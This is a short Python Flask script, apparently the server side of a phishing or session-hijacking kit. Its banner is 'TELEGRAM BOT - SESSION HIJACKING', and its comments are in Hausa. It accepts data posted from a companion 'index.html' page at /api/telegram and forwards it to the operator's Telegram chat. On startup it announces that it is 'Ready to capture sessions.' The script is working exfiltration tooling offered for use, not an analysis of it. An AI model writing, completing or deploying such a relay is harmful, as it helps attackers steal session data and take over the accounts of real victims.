#!/usr/bin/env python3
# ============================================================
# TELEGRAM BOT - SESSION HIJACKING
# ============================================================

import requests
import json
import os
from datetime import datetime
from flask import Flask, request, jsonify

# ============================================================
# CONFIGURATION
# ============================================================

BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"
CHAT_ID = "YOUR_CHAT_ID_HERE"

app = Flask(__name__)

# ============================================================
# FUNCTIONS
# ============================================================

def send_message(text):
    """Aika saƙo zuwa Telegram"""
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = {
        "chat_id": CHAT_ID,
        "text": text,
        "parse_mode": "HTML"
    }
    
    try:
        response = requests.post(url, json=data)
        if response.status_code == 200:
            print("✅ Message sent!")
            return True
        else:
            print(f"❌ Error: {response.text}")
            return False
    except Exception as e:
        print(f"❌ Error: {e}")
        return False

# ============================================================
# API ENDPOINTS
# ============================================================

@app.route('/api/telegram', methods=['POST'])
def telegram_webhook():
    """Karɓar saƙo daga index.html"""
    try:
        data = request.json
        message = data.get('message', '')
        
        if message:
            send_message(message)
            return jsonify({"success": True, "message": "Notification sent"})
        else:
            return jsonify({"success": False, "message": "No message"}), 400
    except Exception as e:
        return jsonify({"success": False, "message": str(e)}), 500

# ============================================================
# MAIN
# ============================================================

if __name__ == "__main__":
    print("="*50)
    print("🤖 TELEGRAM BOT - SESSION HIJACKING")
    print("="*50)
    print("🚀 Starting server on port 5000...")
    print("="*50)
    
    send_message("🤖 Session Hijacking Bot is running!\n\n✅ Ready to capture sessions.")
    
    app.run(host='0.0.0.0', port=5000, debug=False)
